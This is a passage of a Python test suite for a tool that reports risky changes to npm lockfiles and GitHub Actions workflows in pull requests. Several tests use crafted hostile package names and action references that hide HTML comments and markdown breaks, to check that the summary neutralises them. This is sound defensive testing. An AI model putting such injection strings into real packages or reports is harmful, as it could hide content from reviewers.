        with mock.patch.object(diff, "SOCKET_SECONDS", 0.2):
            # Python 3.9 calls it timeout, and later ones TimeoutError.
            self.assertIn(self.refused("silent"), ("its download failed (timeout)", "its download failed (TimeoutError)"))


class RealTrees(Case):
    """Shapes npm writes that a small made-up lockfile doesn't have."""

    def workspace(self, **member):
        out = tree()
        entries = out["package-lock.json"]["packages"]
        entries["packages/web"] = dict({"name": "web", "version": "1.0.0"}, **member)
        entries["node_modules/web"] = {"resolved": "packages/web", "link": True}
        return out, entries

    def test_what_a_workspace_names_is_direct_and_what_that_needs_isnt(self):
        base, _ = self.workspace()
        head, entries = self.workspace(devDependencies={"tool": "^1.0.0"})
        entries["node_modules/tool"] = pkg("tool", "1.0.0", {"part": "^1.0.0"})
        entries["node_modules/part"] = pkg("part", "1.0.0")
        report, _ = self.compare(base, head)
        self.assertEqual({f["package"]: f.get("via") for f in report["findings"]}, {"tool": None, "part": ["tool"]})

    def test_via_follows_a_link_into_its_workspace(self):
        sides = []
        for _ in range(2):
            side, entries = self.workspace(dependencies={"mid": "1"})
            side["package.json"]["dependencies"]["web"] = entries[""]["dependencies"]["web"] = "*"
            entries["node_modules/mid"] = pkg("mid", "1.0.0")
            sides.append((side, entries))
        (base, _), (head, entries) = sides
        entries["node_modules/mid"] = pkg("mid", "1.0.1", {"deep": "1"})
        entries["node_modules/deep"] = pkg("deep", "1.0.0")
        report, _ = self.compare(base, head)
        self.assertEqual(self.of(report, "NPM-ADDED"), [{"rule": "NPM-ADDED", "package": "deep", "detail": "added at 1.0.0",
                                               "via": ["mid", "web"]}])

    def test_dev_optional_and_peer_dependencies_are_read(self):
        for section in ("devDependencies", "optionalDependencies", "peerDependencies"):
            self.assertEqual(diff.specs({section: {"x": "^1"}}), {(section, "x"): "^1"})
            self.assertEqual(diff.dependency_names({section: {"x": "^1"}}), {"x"})

    def test_a_nested_copy_of_a_direct_dependency_names_what_brought_it(self):
        direct = {"lodash": "^4.17.0", "a": "^1.0.0"}
        base = {"lodash": pkg("lodash", "4.17.21"), "a": pkg("a", "1.0.0")}
        head = {"lodash": pkg("lodash", "4.17.21"), "a": pkg("a", "1.0.1", {"lodash": "^3.0.0"}),
                "a/node_modules/lodash": pkg("lodash", "3.10.1")}
        report, _ = self.compare(tree(direct, base), tree(direct, head))
        self.assertEqual([f for f in report["findings"] if f["package"] == "lodash"], [{"rule": "NPM-VERSION", "package": "lodash",
                                               "detail": "4.17.21 to 3.10.1, 4.17.21", "via": ["a"]}])

    def test_only_what_brought_the_new_version_is_named(self):
        direct = {"a": "^1.0.0", "b": "^1.0.0"}
        base = {"a": pkg("a", "1.0.0", {"debug": "^2.6.0"}), "a/node_modules/debug": pkg("debug", "2.6.9"),
                "b": pkg("b", "1.0.0")}
        head = dict(base, b=pkg("b", "1.0.1", {"debug": "^4.3.0"}), debug=pkg("debug", "4.3.4"))
        report, _ = self.compare(tree(direct, base), tree(direct, head))
        self.assertEqual([f["via"] for f in report["findings"] if f["package"] == "debug"], [["b"]])

    def test_a_bundled_copy_with_no_hash_or_url_isnt_a_change(self):
        head = dict(PACKAGES, **{"express/node_modules/accepts": {"version": "1.3.8", "inBundle": True}})
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(report["findings"], [])

    def test_a_hash_or_a_url_taken_away_is_reported(self):
        report, _ = self.compare(tree(), tree(packages=dict(PACKAGES, accepts={"version": "1.3.8"})))
        self.assertEqual(self.rules(report), ["NPM-INTEGRITY-CHANGED", "NPM-SOURCE-CHANGED"])

    def test_a_hash_the_base_never_had_isnt_a_change(self):
        base = dict(PACKAGES, accepts={"version": "1.3.8", "resolved": tgz("accepts", "1.3.8")})
        report, _ = self.compare(tree(packages=base), tree())
        self.assertEqual(report["findings"], [])

    def test_a_scope_written_with_a_percent_sign_is_the_same_url(self):
        scoped = pkg("@a/b", "1.0.0")
        escaped = dict(scoped, resolved=scoped["resolved"].replace("@a/b", "@a%2fb"))
        self.assertNotEqual(scoped, escaped)
        report, _ = self.compare(tree(packages=dict(PACKAGES, **{"@a/b": scoped})),
                                 tree(packages=dict(PACKAGES, **{"@a/b": escaped})))
        self.assertEqual(report["findings"], [])

    def test_a_package_added_from_an_approved_mirror(self):
        hub = "https://npm.pkg.github.com"
        mirrors = diff.mirrors_from({"registry_mirrors": [MIRROR + "/", hub]}, "x", diff.Findings())

        def kind(resolved, approved):
            return diff.source_of({"version": "1.0.0", "resolved": resolved}, "@acme/ui", approved)[0]
        for resolved in (tgz("@acme/ui", "1.0.0", MIRROR), MIRROR + "/@acme/ui/-/@acme/ui-1.0.0.tgz",
                         hub + "/download/@acme/ui/1.0.0/abc123"):
            with self.subTest(resolved=resolved):
                self.assertEqual(kind(resolved, mirrors), "registry")
                self.assertNotEqual(kind(resolved, []), "registry")
        self.assertEqual(kind(hub + "/download/@acme/evil/1.0.0/abc123", mirrors), "mismatch")
        self.assertEqual(kind(NPM + "/download/@acme/ui/1.0.0/abc123", mirrors), "mismatch")

    def test_a_package_added_from_an_approved_mirror_is_only_an_addition(self):
        config = {diff.CONFIG: {"registry_mirrors": [MIRROR]}}
        head = dict(PACKAGES, thing=pkg("thing", "1.0.0", registry=MIRROR))
        report, _ = self.compare(tree(**config), tree(dict(DIRECT, thing="^1.0.0"), head, **config))
        self.assertEqual(self.rules(report), ["NPM-ADDED"])

    def test_a_mirror_list_that_isnt_urls_is_an_input_error(self):
        config = {diff.CONFIG: {"registry_mirrors": ["npm.example"]}}
        report, _ = self.compare(tree(**config), tree(**config))
        self.assertEqual(self.rules(report), ["NPM-INPUT-ERROR"])

    def test_an_advisory_on_an_aliased_package_names_what_brought_it(self):
        packages = dict(PACKAGES, express=pkg("express", "4.18.0", {"accepts": "~1.3.8", "old-accepts": "1"}))
        packages["old-accepts"] = dict(pkg("lodash", "1.0.0"), name="lodash")
        report, _ = self.compare(tree(packages=packages), tree(packages=packages),
                                 osv_head=osv(("lodash", "1.0.0", "GHSA-new2-0000-0000", [])))
        self.assertEqual([f.get("via") for f in self.of(report, "NPM-OSV-NEW")], [["express"]])

    def test_a_missing_base_scan_is_an_input_error(self):
        report, _ = self.compare(tree(), tree(), osv_base=MISSING)
        self.assertEqual(self.rules(report), ["NPM-INPUT-ERROR"])

    def test_a_removed_npmrc_setting_and_a_scoped_publish_registry(self):
        head = tree()
        head["package.json"] = manifest(DIRECT, publishConfig={"@a:registry": ELSEWHERE, "access": "public"})
        report, _ = self.compare(tree(**{NPMRC_STAND_IN: "ignore-scripts=true\n"}), dict(head, **{NPMRC_STAND_IN: ""}))
        self.assertEqual([f["detail"] for f in report["findings"]],
                         ["setting ignore-scripts removed",
                          "publishConfig.@a:registry changed to {}, was none".format(ELSEWHERE)])

    def test_specs_that_arent_versions(self):
        for spec, taken in (("^1.0.0", None), (">=1 <2 || 3.x", None), ("latest", None), ("npm:a@1", None),
                            ("../loc", "a local path"), (".loc", "a local path"), ("./x.tgz", "a local path"), ("file:x", "a local path"),
                            ("a/b", "git"), ("github:a/b#c", "git"), ("https://x.example/a.tgz", "a URL"),
                            ("https:/x.example/a.tgz", "a URL"),
                            ("host:a/b", "somewhere other than a registry")):
            self.assertEqual(diff.spec_taken_from(spec), taken, spec)


class Summary(Case):
    def test_a_hostile_package_name_comes_out_inert(self):
        name = "evil`pkg<!-- hidden -->\n@someone"
        head = dict(PACKAGES, express=pkg("express", "4.18.0", {"accepts": "~1.3.8", name: "1.0.0"}))
        head[name] = pkg(name, "1.0.0")
        report, summary = self.compare(tree(), tree(packages=head))
        self.assertEqual([f["package"] for f in self.of(report, "NPM-ADDED")], [name])
        self.assertNotIn("<", summary)
        self.assertNotIn(">", summary)
        for line in summary.splitlines():
            self.assertFalse(line.startswith("@"), line)
            self.assertEqual(line.count("`") % 2, 0, line)
            if "someone" in line:
                self.assertRegex(line, r"`[^`]*@someone[^`]*`")

    def test_a_long_value_is_cut(self):
        name = "a" * 500
        direct = dict(DIRECT, **{name: "1.0.0"})
        report, summary = self.compare(tree(), tree(direct, dict(PACKAGES, **{name: pkg(name, "1.0.0")})))
        self.assertEqual(self.of(report, "NPM-ADDED")[0]["package"], name)
        self.assertLessEqual(max(len(span) for span in re.findall(r"`([^`]*)`", summary)), diff.CUT)

    def test_the_summary_lists_fifty_and_counts_the_rest(self):
        added = {"pkg-{:02d}".format(i): pkg("pkg-{:02d}".format(i), "1.0.0") for i in range(60)}
        direct = dict(DIRECT, **{name: "1.0.0" for name in added})
        report, summary = self.compare(tree(), tree(direct, dict(PACKAGES, **added)))
        self.assertEqual(len(report["findings"]), 60)
        self.assertEqual(len([line for line in summary.splitlines() if line.startswith("- **")]), 50)
        self.assertIn("- and 10 more in the JSON report.", summary)
        self.assertIn("60 findings: 60 NPM-ADDED.", summary)

    def test_what_couldnt_be_read_comes_before_what_was(self):
        self.assertEqual(diff.RULES[:4],
                         ("NPM-OSV-NEW", "NPM-INPUT-ERROR", "NPM-LOCK-UNSUPPORTED", "NPM-SOURCE-UNEXPECTED"))

    def test_every_rule_id_is_fixed(self):
        self.assertEqual(set(diff.RULES), {
            "NPM-ADDED", "NPM-REMOVED", "NPM-VERSION", "NPM-OSV-NEW", "NPM-SOURCE-CHANGED", "NPM-GIT-OR-URL",
            "NPM-INTEGRITY-CHANGED", "NPM-REGISTRY-CONFIG", "NPM-MANIFEST-WITHOUT-LOCK",
            "NPM-LOCK-WITHOUT-MANIFEST", "NPM-LOCK-UNSUPPORTED", "NPM-INPUT-ERROR",
            "NPM-SOURCE-UNEXPECTED", "NPM-ALIAS", "NPM-LINK", "NPM-LOCKFILE-CHANGED", "NPM-LOCK-INCOMPLETE",
            "ACTIONS-ADDED", "ACTIONS-REMOVED", "ACTIONS-MOVED", "ACTIONS-UNPINNED", "ACTIONS-NEW-OWNER",
            "ACTIONS-PERMISSIONS", "ACTIONS-UNREADABLE", "NPM-INSTALL-SCRIPT"})


SHA, OTHER_SHA = "1" * 40, "2" * 40
CHECKOUT = "actions/checkout@" + SHA
CI = ".github/workflows/ci.yml"
READ = "permissions:\n  contents: read\n"
WRITE = "permissions:\n  contents: write\n"


def in_job(block):
    """A workflow's top-level block, indented to be a job's."""
    return "".join("    " + line + "\n" for line in block.splitlines())


def workflow(*uses, **parts):
    """A workflow with one job, a step for each `uses`, and `top`, `job` and `steps` text where each belongs."""
    return ("on: push\n" + parts.get("top", READ) + "jobs:\n  build:\n    runs-on: ubuntu-latest\n" + parts.get("job", "")
            + "    steps:\n      - run: echo it's here\n" + "".join("      - uses: " + one + "\n" for one in uses)
            + parts.get("steps", ""))


def action(*uses, **parts):
    """A composite action's action.yml, with a step for each `uses`, and `steps` text after them."""
    return ("name: x\ndescription: what it does\nruns:\n  using: composite\n  steps:\n    - run: echo it's here\n"
            "      shell: bash\n" + "".join("    - uses: " + one + "\n" for one in uses) + parts.get("steps", ""))


class WorkflowCase(Case):
    def found(self, base, head):
        """The findings, as (rule, package, detail), between two sides: ci.yml's text, or {file name: text}."""
        return self.found_at(*({".github/workflows/" + name: text for name, text in side.items()}
                               if isinstance(side, dict) else {CI: side} for side in (base, head)))

    def found_at(self, base, head):
        """The same, between two sides that are {path from the root: text}."""
        self.setUp()
        report, self.summary = self.compare(base, head)
        return [(f["rule"], f["package"], f["detail"]) for f in report["findings"]]


class WorkflowActions(WorkflowCase):
    def test_an_action_added_removed_or_moved(self):
        one, two = workflow(CHECKOUT), workflow(CHECKOUT, "actions/cache@" + SHA)
        self.assertEqual(self.found(one, two), [("ACTIONS-ADDED", "actions/cache", "added at " + SHA + " in " + CI)])
        self.assertIn("`actions/cache`", self.summary)
        self.assertEqual(self.found(two, one), [("ACTIONS-REMOVED", "actions/cache", "removed from " + CI + ", was at " + SHA)])
        self.assertEqual(self.found(one, workflow("actions/checkout@" + OTHER_SHA)),
                         [("ACTIONS-MOVED", "actions/checkout", SHA + " to " + OTHER_SHA + " in " + CI)])

    def test_one_step_of_several_that_use_the_same_action(self):
        a, b = CHECKOUT, "actions/checkout@" + OTHER_SHA
        self.assertEqual(self.found(workflow(a, a, b), workflow(a, b, b)),
                         [("ACTIONS-MOVED", "actions/checkout", SHA + " to " + OTHER_SHA + " in " + CI)])
        self.assertEqual(self.found(workflow(a), workflow(a, a)),
                         [("ACTIONS-ADDED", "actions/checkout", "used in more places in " + CI + ", at " + SHA)])
        self.assertEqual(self.found(workflow(a, a), workflow(a)),
                         [("ACTIONS-REMOVED", "actions/checkout", "used in fewer places in " + CI + ", was at " + SHA)])

    def test_a_reference_that_isnt_a_full_commit_sha(self):
        for ref in ("v4", "main", SHA[:7], SHA + "1", SHA[:39] + "g"):
            with self.subTest(ref=ref):
                self.assertEqual(self.found(workflow(CHECKOUT), workflow("actions/checkout@" + ref)), [
                    ("ACTIONS-UNPINNED", "actions/checkout",
                     CI + " uses it at " + ref + ", which isn't a full 40-character commit SHA"),
                    ("ACTIONS-MOVED", "actions/checkout", SHA + " to " + ref + " in " + CI)])
        self.assertEqual(self.found(workflow(CHECKOUT), workflow("actions/checkout"))[0][2],
                         CI + " uses it at no reference, which isn't a full 40-character commit SHA")

    def test_a_container_image_is_unpinned_even_by_its_digest_and_keeps_its_name(self):
        digest = "sha256:" + "a" * 64
        found = self.found(workflow(CHECKOUT), workflow(CHECKOUT, "docker://ghcr.io/some/image:1.2@" + digest))
        self.assertEqual([(rule, package) for rule, package, _detail in found],
                         [(rule, "docker://ghcr.io/some/image") for rule in
                          ("ACTIONS-UNPINNED", "ACTIONS-NEW-OWNER", "ACTIONS-ADDED")])
        self.assertIn("1.2@" + digest, found[0][2])
        self.assertTrue(found[1][2].endswith("anything from docker://ghcr.io/some"), found[1])
        self.assertIn("`docker://ghcr.io/some/image`", self.summary)

    def test_an_image_tag_that_moves(self):
        found = self.found(workflow("docker://alpine:3.19"), workflow("docker://alpine:3.20"))
        self.assertEqual([found[-1]], [("ACTIONS-MOVED", "docker://alpine", "3.19 to 3.20 in " + CI)])
        self.assertEqual(len(found), 2)

    def test_an_owner_no_base_workflow_used(self):
        head = workflow(CHECKOUT, "someone/tool@" + SHA)
        added = ("ACTIONS-ADDED", "someone/tool", "added at " + SHA + " in " + CI)
        self.assertEqual(self.found(workflow(CHECKOUT), head), [
            ("ACTIONS-NEW-OWNER", "someone/tool", CI + " uses it, and no workflow or local action this check could read "
             "on the base uses anything from someone"), added])
        # Another workflow on the base used that owner, in another case.
        other = {"other.yml": workflow("SomeOne/else@" + SHA)}
        self.assertEqual(self.found(dict(other, **{"ci.yml": workflow(CHECKOUT)}), dict(other, **{"ci.yml": head})), [added])

    def test_an_image_isnt_from_the_owner_its_named_like(self):
        self.assertIn("ACTIONS-NEW-OWNER", [rule for rule, _p, _d in self.found(
            workflow(CHECKOUT), workflow(CHECKOUT, "docker://actions/thing:1"))])

    def test_a_workflow_a_job_calls(self):
        def calls(ref):
            return "on: push\n" + READ + "jobs:\n  call:\n    uses: org/repo/.github/workflows/x.yml@" + ref + "\n"
        name = "org/repo/.github/workflows/x.yml"
        self.assertEqual(self.found(calls(SHA), calls("v1")), [
            ("ACTIONS-UNPINNED", name, CI + " uses it at v1, which isn't a full 40-character commit SHA"),
            ("ACTIONS-MOVED", name, SHA + " to v1 in " + CI)])

    def test_a_new_workflow_file_and_a_deleted_one(self):
        both = {"ci.yml": workflow(CHECKOUT), "new.yaml": workflow("actions/cache@v4", top=WRITE)}
        one = {"ci.yml": both["ci.yml"]}
        self.assertEqual([rule for rule, _p, _d in self.found(one, both)],
                         ["ACTIONS-PERMISSIONS", "ACTIONS-UNPINNED", "ACTIONS-ADDED"])
        self.assertEqual(self.found(both, one),
                         [("ACTIONS-REMOVED", "actions/cache", "removed from .github/workflows/new.yaml, was at v4")])

    def test_what_isnt_reported(self):
        old = workflow("actions/checkout@v4")
        for name, base, head in (
                ("a local action", old, workflow("actions/checkout@v4", "./.github/actions/x")),
                ("a local workflow", old, old + "  call:\n    uses: ./.github/workflows/x.yml\n"),
                ("an unpinned reference in a file edited elsewhere", old, old.replace("echo", "printf")),
                ("the same action in another case", old, workflow("Actions/Checkout@v4")),
                ("the same reference written another way", old, workflow("'actions/checkout@v4' # v4")),
                ("text in a script", old, workflow("actions/checkout@v4", steps=(
                    "      - run: |\n          uses: someone/tool@v1\n\n           permissions: write-all\n")))):
            with self.subTest(name=name):
                self.assertEqual(self.found(base, head), [])
                self.assertNotIn("No change", self.summary)
                self.assertIn("Read their diff", self.summary)
        self.assertEqual(self.found(old, old), [])
        self.assertIn("No change", self.summary)

    def test_a_hostile_reference_comes_out_inert(self):
        self.found(workflow(CHECKOUT), workflow(CHECKOUT, '"evil/`x`<!-- hidden -->@someone"'))
        self.assertIn("someone", self.summary)
        self.assertNotIn("<", self.summary)
        for line in self.summary.splitlines():
            self.assertEqual(line.count("`") % 2, 0, line)


class WorkflowsAndPackages(WorkflowCase):
    def test_a_workflow_and_a_package_that_cant_be_read_on_one_pull_request(self):
        accepts = tree(packages=dict(PACKAGES, accepts=pkg("accepts", "1.3.9", registry=ELSEWHERE)))
        report, summary = self.compare(dict(tree(), **{CI: workflow(CHECKOUT)}),
                                       dict(accepts, **{CI: "jobs: &anchor\n"}))
        rules = [(f["rule"], f["package"]) for f in report["findings"]]
        self.assertIn(("ACTIONS-UNREADABLE", CI), rules)
        self.assertIn(("NPM-INSTALL-SCRIPT", "accepts"), rules)
        self.assertNotIn("NPM-INPUT-ERROR", [rule for rule, _package in rules])
        self.assertIn("List it there if you approve it", summary)


class WorkflowPermissions(WorkflowCase):
    def grants(self, was, now, was_job="", now_job=""):
        found = self.found(workflow(CHECKOUT, top=was, job=was_job), workflow(CHECKOUT, top=now, job=now_job))
        self.assertEqual({(rule, package) for rule, package, _detail in found} - {("ACTIONS-PERMISSIONS", CI)}, set())
        return [detail for _rule, _package, detail in found]

    GONE = " has no permissions block any more, so the repository's default applies, which this check can't see"

    def test_a_workflow_that_grants_more(self):
        for now, said in ((WRITE, "contents: write (was read)"), (READ + "  issues: write\n", "issues: write (was none)"),
                          ("permissions: {contents: read, 'id-token': write} # why\n", "id-token: write (was none)"),
                          ("permissions: read-all\n", "every scope: read (was none)"),
                          ("permissions: 'write-all'\n", "every scope: write (was none), contents: write (was read)")):
            with self.subTest(now=now):
                self.assertEqual(self.grants(READ, now), ["the workflow now grants " + said])

    def test_a_job_that_grants_more(self):
        self.assertEqual(self.grants(READ, READ, in_job(READ), in_job(WRITE)),
                         ["job build now grants contents: write (was read)"])
        # The base's job had the workflow's.
        self.assertEqual(self.grants(READ, READ, "", in_job(READ + "  issues: write\n")),
                         ["job build now grants issues: write (was none)"])

    def test_a_block_that_was_removed(self):
        self.assertEqual(self.grants(READ, ""), ["the workflow" + self.GONE])
        self.assertEqual(self.grants("permissions: {}\n", ""), ["the workflow" + self.GONE])
        self.assertEqual(self.grants("", "", in_job(READ), ""), ["job build" + self.GONE])
        self.assertEqual(self.grants(WRITE, WRITE, in_job(READ), ""), ["job build now grants contents: write (was read)"])

    def test_a_new_job(self):
        deploy = "  deploy:\n    permissions: write-all\n    steps:\n      - run: x\n"
        self.assertEqual([detail for _r, _p, detail in self.found(workflow(CHECKOUT), workflow(CHECKOUT) + deploy)],
                         ["job deploy now grants every scope: write (was none), contents: write (was read)"])

    def test_a_block_where_the_base_had_none(self):
        self.assertEqual(self.grants("", WRITE),
                         ["the workflow now asks for contents: write, and had no permissions block on the base"])
        self.assertEqual(self.grants("", "", "", in_job("permissions: write-all")),
                         ["job build now asks for every scope: write, and had no permissions block on the base"])
        for now in (READ, "permissions: read-all\n", "permissions: {}\n"):
            self.assertEqual(self.grants("", now), [], now)

    def test_a_block_that_grants_no_more(self):
        for was, now, was_job, now_job in (
                (WRITE, READ, "", ""), (READ, "permissions: {}\n", "", ""), ("permissions: write-all\n", WRITE, "", ""),
                (READ, "permissions: { contents: \"read\" }\n", "", ""), (READ, READ, in_job(READ), ""),
                (READ, READ, in_job(WRITE), ""), (WRITE, WRITE, "", in_job(READ)),
                (READ, READ, in_job(WRITE), in_job(WRITE + "  issues: none\n"))):
            with self.subTest(was=was, now=now, was_job=was_job, now_job=now_job):
                self.assertEqual(self.grants(was, now, was_job, now_job), [])


class WorkflowReader(WorkflowCase):
    # Forms workflows are written in, and text that only looks like a key.
    SAMPLE = """---
# a comment
"on" : [push, 'pull_request']
permissions: { contents: read, 'issues': "write" } # why
env:
  NOTE: it's fine
jobs:
  build:
    runs-on: ubuntu-latest
    if: github.actor != 'x' &&
      github.ref == 'y'
    strategy:
      matrix:
        pair:
          - - 1
            - 2
          -   os: [a, "b]"]
    permissions:
      contents : none
    steps:
    - uses : "actions/checkout@v4" # v4
      with:
        text: |2-
            uses: not/this@v1
          uses: nor/this@v1

    -
      name: >
        uses: nor/that@v1
      uses:\t'a/b/c@main'
    # between
    - run: echo it's done
  call:
    permissions: read-all
    uses: ./.github/workflows/x.yml
"""

    def test_the_forms_workflows_are_written_in(self):
        read = ({None: 0, "contents": 1, "issues": 2}, {"build": {None: 0, "contents": 0}, "call": {None: 1}},
                ["actions/checkout@v4", "a/b/c@main", "./.github/workflows/x.yml"])
        for text in (self.SAMPLE, "\ufeff" + self.SAMPLE.replace("\n", "\r\n")):
            self.assertEqual(diff.read_workflow(("file", text.encode("utf-8"))), read)

    def test_real_workflows_are_read_in_full(self):
        """Every uses: a plain search finds in this repo's workflows, the reader finds too."""
        examples = ROOT / "examples" / "ci"
        paths = sorted((ROOT / ".github" / "workflows").glob("*.yml")) + [examples / name for name in (
            "aws-review-drift.yml", "loop.yml", "npm-dep-diff.yml", "project-checks.yml", "review-pr.yml")]
        self.assertGreater(len(paths), 5)
        for path in paths:
            with self.subTest(path=path.name):
                _whole, jobs, uses = diff.read_workflow(("file", path.read_bytes()))
                self.assertTrue(jobs)
                self.assertEqual(uses, re.findall(r"(?m)^ +(?:- )?uses: ([^\s#]+)", path.read_text(encoding="utf-8")))

    def unreadable(self):
        """{what's wrong: a workflow the reader has to refuse}"""
        good = workflow(CHECKOUT)
        return {
            "not UTF-8": good.encode("utf-8") + b"# \xff\n",
            "a control character": good + "# \x01\n",
            "a line break only some tools know": good + "# \u2028      - uses: a/b@v1\n",
            "a tab in the indentation": good + "\tx: 1\n",
            "a tab after a dash": workflow(steps="      -\tuses: a/b@v1\n"),
            "an anchor": workflow("&a a/b@v1"),
            "an alias": workflow(job="    env: *shared\n"),
            "a tag": workflow("!!str a/b@v1"),
            "a merge key": workflow(job="    <<: {a: b}\n"),
            "a repeated key": workflow(job="    runs-on: x\n"),
            "a second document": good + "---\n" + good,
            "the end of a document": good + "...\n",
            "a directive": "%YAML 1.2\n---\n" + good,
            "a quote left open": workflow('"a/b@v1'),
            "something after a quote": workflow('"a/b@v1" x'),
            "a bracket left open": workflow(job="    needs: [a,\n      b]\n"),
            "a comment inside a bracket": workflow(job="    needs: [a, # b]\n"),
            "jobs in brackets": "on: push\njobs: {b: {steps: []}}\n",
            "steps in brackets": "on: push\njobs:\n  b:\n    steps: [{uses: a/b@v1}]\n",
            "a step in brackets": workflow(steps="      - {uses: a/b@v1}\n"),
            "a uses on the next line": workflow("\n          a/b@v1"),
            "a uses as a block of text": workflow("|\n          a/b@v1"),
            "a uses over two lines": workflow("a/b\n          @v1"),
            "a uses with nothing in it": workflow(""),
            "a uses that's a list": workflow("[a/b@v1]"),
            "an escape in a uses": workflow('"a\\u002fb@v1"'),
            "an escape in a key": workflow(steps='      - "us\\u0065s": a/b@v1\n'),
            "a key in another case": workflow(steps="      - USES: a/b@v1\n"),
            "a key after a question mark": workflow(steps="      - ? uses\n        : a/b@v1\n"),
            "a key inside a value": workflow("a/b@v1 uses: c/d@v1"),
            "a value that goes on after a comment": workflow("a/b@v1 # c\n          d"),
            "indentation that fits nothing": good + "   x: 1\n",
            "an unknown permission level": workflow(top="permissions:\n  contents: admin\n"),
            "an unknown permission word": workflow(top="permissions: all\n"),
            "permissions with nothing in them": workflow(top="permissions:\n"),
            "permissions as a list": workflow(top="permissions: [contents]\n"),
            "a permission twice in brackets": workflow(top="permissions: {contents: read, contents: write}\n"),
            "no jobs": "on: push\n",
            "an empty file": "",
            "nesting past any limit": good + "x:\n  " + "- " * 3000 + "y\n",
        }

    def test_what_the_reader_cant_follow_is_reported(self):
        for name, text in self.unreadable().items():
            with self.subTest(name=name):
                found = self.found(workflow(CHECKOUT), text)
                self.assertEqual([(rule, package) for rule, package, _detail in found], [("ACTIONS-UNREADABLE", CI)], found)
                self.assertTrue(found[0][2].startswith("head/" + CI + " couldn't be read, so what changed in it wasn't "
                                                       "compared: "), found)
        self.assertIn("ACTIONS-UNREADABLE", self.summary)

    def test_an_unreadable_base_and_an_unreadable_pair(self):
        bad = "jobs: *all\n"
        found = self.found(bad, workflow(CHECKOUT))
        self.assertEqual([rule for rule, _p, _d in found], ["ACTIONS-UNREADABLE"])
        self.assertTrue(found[0][2].startswith("base/" + CI), found)
        self.assertEqual(len(self.found(bad, bad + "# edited\n")), 1)

    def test_one_unreadable_file_costs_no_other_its_findings(self):
        found = self.found({"a.yml": workflow(CHECKOUT), "b.yml": workflow(CHECKOUT)},
                           {"a.yml": "jobs: [\n", "b.yml": workflow("actions/checkout@v4")})
        self.assertEqual([rule for rule, _p, _d in found], ["ACTIONS-UNREADABLE", "ACTIONS-UNPINNED", "ACTIONS-MOVED"])

    def test_an_unreadable_file_nobody_changed_isnt_reported(self):
        bad = {"bad.yml": "jobs: [\n"}
        self.assertEqual(self.found(bad, bad), [])
        self.assertEqual([rule for rule, _p, _d in self.found(
            dict(bad, **{"ci.yml": workflow(CHECKOUT)}), dict(bad, **{"ci.yml": workflow()}))], ["ACTIONS-REMOVED"])

    def test_a_file_too_large_to_read(self):
        with mock.patch.object(diff, "WORKFLOW_BYTES", 10):
            found = self.found(workflow(CHECKOUT), workflow("a/b@v1"))
        self.assertEqual([rule for rule, _p, _d in found], ["ACTIONS-UNREADABLE"])
        self.assertIn("over 10 bytes", found[0][2])

    def linked(self, place, sides=("head",)):
        """The findings when `place`, in each of `sides`, is a symlink to somewhere else that has a workflow."""
        self.setUp()
        outside = self.dir / "outside"
        (outside / "workflows").mkdir(parents=True)
        for path in (outside / "ci.yml", outside / "workflows" / "ci.yml"):
            path.write_text(workflow("from-outside/tool@v1"))
        target = {CI: outside / "ci.yml", ".github/workflows": outside / "workflows", ".github": outside}[place]
        for side in ("base", "head"):
            self.write_side(side, {} if side in sides else {CI: workflow(CHECKOUT)}, None)
            if side in sides:
                link = self.dir / side / place
                link.parent.mkdir(parents=True, exist_ok=True)
                try:
                    os.symlink(str(target), str(link), target_is_directory=target.is_dir())
                except (OSError, NotImplementedError):
                    self.skipTest("this system can't make a symlink")
        result, report, summary = self.cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("from-outside", json.dumps(report) + summary)
        return [(f["rule"], f["package"], f["detail"]) for f in report["findings"]]

    def test_a_symlink_is_reported_and_never_followed(self):
        found = self.linked(CI)
        self.assertEqual([found[0][:2]], [("ACTIONS-UNREADABLE", CI)])
        self.assertTrue(found[0][2].endswith("it's a symlink"), found)
        self.assertEqual(len(found), 1)
        for place in (".github/workflows", ".github"):
            for side in ("head", "base"):
                with self.subTest(place=place, side=side):
                    self.assertEqual(self.linked(place, (side,)), [(
                        "ACTIONS-UNREADABLE", ".github/workflows", side + "/.github/workflows is a symlink or inside one, "
                        "which is never followed, so no workflow was compared")])
        self.assertEqual(self.linked(CI, ("base", "head")), [])


TOOL = "tools/build/action.yml"
IN_WORKFLOWS = ".github/workflows/action.yml"
NODE = "name: x\ndescription: y\nruns:\n  using: node20\n  main: dist/index.js\n"
DOCKER = NODE.replace("node20", "docker").replace("main: dist/index.js", "image: docker://alpine:3.19")


class LocalActions(WorkflowCase):
    """An action.yml or action.yaml anywhere in the repo, and the outside actions its steps use."""

    def test_an_action_added_removed_or_moved(self):
        cache = "actions/cache@" + SHA
        for path in (TOOL, "action.yaml", ".github/actions/x/action.yml", ".github/workflows/sub/action.yml",
                     "action.yml/action.yaml"):  # the last is in a folder with an action's name
            with self.subTest(path=path):
                one, two = {path: action(CHECKOUT)}, {path: action(CHECKOUT, cache)}
                self.assertEqual(self.found_at(one, two), [("ACTIONS-ADDED", "actions/cache", "added at " + SHA + " in " + path)])
                self.assertEqual(self.found_at(two, one),
                                 [("ACTIONS-REMOVED", "actions/cache", "removed from " + path + ", was at " + SHA)])
                self.assertEqual(self.found_at(one, {path: action("actions/checkout@" + OTHER_SHA)}),
                                 [("ACTIONS-MOVED", "actions/checkout", SHA + " to " + OTHER_SHA + " in " + path)])

    def test_a_new_file_and_a_deleted_one(self):
        one = {CI: workflow(CHECKOUT)}
        both = dict(one, **{TOOL: action("actions/cache@" + SHA)})
        self.assertEqual(self.found_at(one, both), [("ACTIONS-ADDED", "actions/cache", "added at " + SHA + " in " + TOOL)])
        self.assertEqual(self.found_at(both, one),
                         [("ACTIONS-REMOVED", "actions/cache", "removed from " + TOOL + ", was at " + SHA)])

    def test_a_reference_that_isnt_a_full_commit_sha(self):
        self.assertEqual(self.found_at({TOOL: action(CHECKOUT)}, {TOOL: action("actions/checkout@v4")}), [
            ("ACTIONS-UNPINNED", "actions/checkout", TOOL + " uses it at v4, which isn't a full 40-character commit SHA"),
            ("ACTIONS-MOVED", "actions/checkout", SHA + " to v4 in " + TOOL)])

    def test_an_owner_counts_wherever_the_base_used_it(self):
        new, step = "someone/tool@" + SHA, "someone/else@" + SHA
        for path, text in ((TOOL, action), (CI, workflow)):
            with self.subTest(path=path):
                base, head = {path: text(CHECKOUT)}, {path: text(CHECKOUT, new)}
                added = ("ACTIONS-ADDED", "someone/tool", "added at " + SHA + " in " + path)
                self.assertEqual(self.found_at(base, head), [
